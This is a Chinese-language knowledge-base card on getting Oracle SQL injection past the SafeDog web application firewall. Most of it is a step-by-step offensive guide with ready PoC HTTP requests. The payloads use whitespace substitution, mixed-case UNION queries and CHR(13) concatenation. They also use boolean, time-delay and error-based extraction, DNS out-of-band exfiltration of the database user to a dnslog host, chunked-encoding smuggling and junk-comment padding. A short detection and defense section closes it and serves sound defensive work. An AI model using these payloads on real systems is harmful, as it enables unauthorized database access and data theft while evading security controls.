---
id: web-generic-sqli-oracle-safedog-whitespace-chr-chunked-bypass
title: Oracle 注入绕过安全狗：空白符替代 fuzz、大小写与 CHR 拼接、注入通道切换、union 分块传输与脏数据兜底
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-safedog-whitespace-chr-channel-bypass
tags:
- sqli
- oracle
- waf-bypass
- safedog
- whitespace
- chunked
- obfuscation
- blind
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V869
  verified_at: '2026-11-16T18:28:10+08:00'
  notes: 已对照原文与59张图片核对：网站安全狗 Apache V3.5/Windows、322/381/613 空白 fuzz、大小写与 CHR(13) 拼接、%00 叠加布尔/延时/报错/DNS 外带、chunked 与脏数据回显 Pass:SYSTEM 均与截图一致；已把 ||chr(10) 修正为实测算例使用的 ||chr(13)，并注明 WAF 邻接规则解释为推断。未在本机复现。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-safedog-whitespace-chr-chunked-bypass/
draft: false
kb_aliases:
- Oracle 注入 bypass 安全狗
- 安全狗 Oracle 注入绕过
- Oracle 空格替换 %00 %0a
- CHR(13) 拼接绕过
- 分块传输绕过安全狗
- 脏数据填充绕过 WAF
---

## 一句话结论

当 Oracle 注入点被安全狗类 WAF 按关键字/正则拦截（典型是 `and 1=1` 这种空格分隔的 payload）时，可以用 %0a/%0b/%2b/%0c/%0d/%00/%09 以及注释 `/**/`、`/*!*/`、括号替代空格，配合关键字大小写随机、在列名前用 `chr(13)||`、列名后用 `||chr(13)` 拼接打断关键字邻接，并把被拦的 union 通道换成布尔/延时/报错/DNS 外带通道继续取数；union 仍被拦时，用 `Transfer-Encoding: chunked` 分块发送或在 payload 中塞入超长注释脏数据，即可整体放行。

## 原理

- **两套解析器的语义差**：安全狗在 URL 解码后的字符串层面用正则匹配 `and\s+1=1`、`union\s+select` 等模式；Oracle SQL 词法把空格、制表符、换行、回车、垂直制表、换页等都当作 token 分隔，注释也等价于空白。凡是 WAF 不认为“空白”而 Oracle 认为可分隔的字节，都能替换空格。原文在安全狗 Apache 版 V3.5（Windows、PHP 5.4.45 + Apache 2.4.23、Oracle 11g XE）上逐项实测：
  - `%0a`、`%0b`、`%2b`（+）、`%0c`、`%0d`、`%00`、`%20`、`%09` 均放行并正常返回数据（Burp Intruder 响应长度 381，正常页）；
  - `%2d`（-）、`%2e`（.）不报错但页面无数据行（长度 322），不可用；
  - `/**/`、`/*60001*/`、`/*!*/`、括号 `()` 同样可当空格：`and/**/1=1`、`and(1=1)` 均返回正常数据。
- **大小写随机**：Oracle 关键字/标识符大小写不敏感，而 WAF 的部分规则是大小写敏感的字符串匹配；`uNIon ALl sELEct 1,'2',(SelEct uSEr fROm test wHEre id=1) fROm dUAl --` 直接放行并回显 `SYSTEM`。
- **CHR 拼接打断关键字邻接**：在结果列前拼 `chr(13)||user`、或在列后拼 `user||chr(13)`，WAF 看到的 `SelEct chr(13)||uSEr` 不再命中 `select\s+user` 一类相邻关键字规则（原文未解释具体规则，此为推断），Oracle 只是在返回值前后加一个回车/换行，数据仍完整回显。
- **通道切换**：union 组合被拦时改走其它注入通道，并用同样的空白替换放行：
  - 布尔：`and%001=(select decode(user,'SYSTEM',1,0) from dual) --`
  - 延时：`and%001=(select decode(substr(user,1,1),'S',dbms_pipe.receive_message('o',5),0) from dual) --`（实测页面耗时 5.34 秒）
  - 报错：`and%001=ctxsys.drithsx.sn(1,(select user from dual)) --`（ORA-20000/DRG-11701 回显 SYSTEM）
  - DNS 外带：`and%00(select utl_inaddr.get_host_address((select user from dual)||'.<dnslog 域名>') from dual) is not null --`（dnslog 收到 `SYSTEM.<子域>` 解析记录）
- **union 的两种兜底**：① `Transfer-Encoding: chunked` 把 union payload 拆进多个 chunk，WAF 不做 de-chunk 重组，后端重组后正常执行（响应回显 `Pass:SYSTEM`）；② 在 `-1` 与 `sELEct` 之间塞入数千位数字组成的超长注释 `/*1029...*/`（脏数据，实测约 6.7KB body），把关键字挤出 WAF 的定长/低成本检测窗口，Oracle 视其为注释，union 正常执行。
- **版本注释的坑（Oracle 特有）**：安全狗对 `/*!65001select*/` 会拦截、对 `/*!650011select*/` 放行，但 Oracle 没有 MySQL 的版本注释语义，`/*!...*/` 整体是普通注释，`select` 被注释掉后报 `ORA-00928: missing SELECT keyword`；再加单引号 `/*!650011'select*/` 又触发告警。因此该文章路线中版本注释不能用于 Oracle，只能走分块传输/脏数据。

## 触发条件

- 后端为 Oracle 且存在字符串拼接型注入点（参数未经绑定变量，直接进入 `oci_parse` 执行）。
- 前置安全狗类 WAF 按字符串/正则匹配 SQL 关键字，会拦截空格分隔的常规 payload（原文为网站安全狗 Apache 版 V3.5，Windows）。
- 攻击者可以发送原始 HTTP 请求（Burp 及 Chunked coding converter 插件）做空白字符 fuzz 与分块编码；注入结果可通过回显、页面差异、延时或 DNS 日志观察。
- 注意 `%00` 能工作取决于 PHP/OCI 对该字节的处理（原文页面回显里 `and%001=1` 显示为 `and1=1`，数据正常返回），换环境需先校准。

## 利用步骤

1. 基线探测：`id=1 and 1=1`、`and 1=2` 被拦截；`id=1 and/**/1=1` 放行，确认是空格/关键字规则。
2. 空格替换 fuzz：Burp Intruder 在 `id=1 and§§1=1` 的 § 位置爆破单字符，按响应长度区分：322（无数据）、381（正常返回）、613（其它页面）；得到可用集 %0a %0b %2b %0c %0d %00 %20 %09 与 `/**/`、`/*!*/`、`()`。
3. 大小写混写 union：`id=-1 uNIon ALl sELEct 1,'2',(SelEct uSEr fROm test wHEre id=1) fROm dUAl --`，回显列位与 `SYSTEM`。
4. 若 union 仍被拦：在列名两侧尝试 `chr(13)||`/`||chr(13)` 打断关键字；再不行改走布尔/延时/报错/外带通道（同样叠加 %00 等空白替换）。
5. union 兜底一：Burp 安装 Chunked coding converter，将 `id=-1 uNIon ALl sELEct ... --/**/` 请求体编码为 chunked 发送（随机长度十六进制前缀），确认回显 `Pass:SYSTEM`。
6. union 兜底二：`id=-1/*<数千位数字>*/sELEct 1,'2',(SelEct uSEr fROm test wHEre id=1) fROm dUAl --`，用超长注释脏数据撑大 body 后放行。
7. 后续按需替换 select 列表取库/表/列数据，或把可用 payload 写成 tamper/脚本自动化。

## PoC

```http
### 空白替换
GET /oracle.php?id=1%20and%001=1 HTTP/1.1
GET /oracle.php?id=1%20and%0a1=1 HTTP/1.1
GET /oracle.php?id=1%20and/**/1=1 HTTP/1.1
GET /oracle.php?id=1%20and(1=1) HTTP/1.1

### 大小写 + CHR 拼接
GET /oracle.php?id=-1%20uNIon%20ALl%20sELEct%201,'2',(SelEct%20chr(13)||uSEr%20fROm%20test%20wHEre%20id=1)%20fROm%20dUAl%20-- HTTP/1.1

### 通道切换（布尔 / 延时 / 报错 / 外带）
GET /oracle.php?id=1%20and%001=(select%20decode(user,'SYSTEM',1,0)%20from%20dual)%20-- HTTP/1.1
GET /oracle.php?id=1%20and%001=(select%20decode(substr(user,1,1),'S',dbms_pipe.receive_message('o',5),0)%20from%20dual)%20-- HTTP/1.1
GET /oracle.php?id=-1%20and%001=ctxsys.drithsx.sn(1,(select%20user%20from%20dual))%20-- HTTP/1.1
GET /oracle.php?id=1%20and%00(select%20utl_inaddr.get_host_address((select%20user%20from%20dual)||'.<dnslog>')%20from%20dual)%20is%20not%20null%20-- HTTP/1.1
```

```http
### 分块传输兜底（chunk 长度可为随机十六进制，重组后为 union payload）
POST /oracle.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

1;xK3
i
2;mQ9
d=
1;zP
-
1;wR
1
...
0

### 脏数据兜底
POST /oracle.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

id=-1/*102921291902192...<数千位数字>...*/sELEct 1,'2',(SelEct uSEr fROm test wHEre id=1) fROm dUAl --
```

说明：以上 payload 均来自原文在 Oracle 11g XE 靶场、安全狗 V3.5 环境下的实测截图；`%00` 与 `+` 的行为依赖中间层实现，换环境先小流量校准。

## 变体与关联

- 同类安全狗绕过（MySQL 方向）：[[web-generic-sqli-safedog-comment-parser-differential-regexp]]（注释填充 fuzz + REGEXP 字符类藏 %23）、[[web-generic-sqli-safedog-inline-comment-newline-info-schema]]（like「%23」+ 内联注释内嵌换行）；本卡是 Oracle 端的空白字符集、大小写、CHR 拼接与通道切换，机制与 DB 方言均不同。
- 分块传输通用原理见 [[web-generic-http-smuggling-chunked-waf-body-inspection-bypass]]；脏数据/定长检测窗口类绕过见 [[web-generic-waf-ngx-lua-truncated-args-body-inspection-bypass]] 与 [[web-generic-file-upload-waf-junk-padding-aspx-content-bypass]]；Burp 分块插件见 [[tools-burp-chunked-converter-aes-rsa-sign-xray-content-type]]。
- Oracle 各通道基础手法见 [[web-generic-sqli-dnslog-oob-exfiltration]]（utl_inaddr 外带）等既有卡。
- 边界：WAF 若先做 SQL 词法/语法解析、对所有空白与注释归一化、并支持 chunked 重组，本组手法失效；Oracle 端版本注释 `/*!...*/` 是普通注释，不能用于藏关键字；`%00` 依赖 PHP/OCI 容忍度，部分组件会截断语句导致语法错误。

## 检测与防御

- 检测：参数中出现 %00/%0b/%0c 等非常规空白、`and/**/`、`/**/union`、关键字大小写混乱、`chr(13)||`/`||chr(10)`、`/*!数字` 组合；`Transfer-Encoding: chunked` 打到普通表单接口；参数总长异常且夹带超长注释；同一参数短时间反复变换空白字符（fuzz 特征）。
- 防御：WAF 先做完整解码、空白/注释归一化与 SQL 词法分析再匹配；支持 chunked 请求体重组后再检测；对超长参数与注释做专项规则；应用侧用绑定变量/参数化查询消除拼接注入，数据库账号最小权限，统一错误页并关闭详细 ORA 报错；及时升级安全狗规则库。
